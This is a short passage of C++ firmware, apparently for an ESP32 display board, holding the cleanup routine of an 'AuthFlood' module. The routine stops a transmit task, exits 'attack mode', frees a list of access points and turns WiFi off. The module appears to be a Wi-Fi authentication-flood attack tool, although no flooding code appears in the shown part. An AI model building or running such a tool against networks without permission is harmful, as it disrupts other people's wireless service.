        if (now - lastDisplayUpdate >= 50) {
            lastDisplayUpdate = now;
            updateAttackDisplay();
        }
    }
}

bool isExitRequested() { return exitRequested; }

void cleanup() {
    // Stop Core 0 TX task if running
    if (attackRunning || afTxTaskRunning) {
        stopAfTask();
    }
    attackRunning = false;
    if (inAttackMode) {
        afExitAttackMode();
    }
    if (afApList) { free(afApList); afApList = nullptr; }
    afNetworkCount = 0;
    initialized = false;
    exitRequested = false;
    targetSelected = false;
    lastStateChange = 0;
    memset(afBarHeat, 0, sizeof(afBarHeat));
    afSweepPos = 0;
    WiFi.mode(WIFI_OFF);

    #if CYD_DEBUG
    Serial.println("[AUTHFLOOD] Cleanup complete — all Core 0 tasks terminated");
    #endif
}

}  // namespace AuthFlood
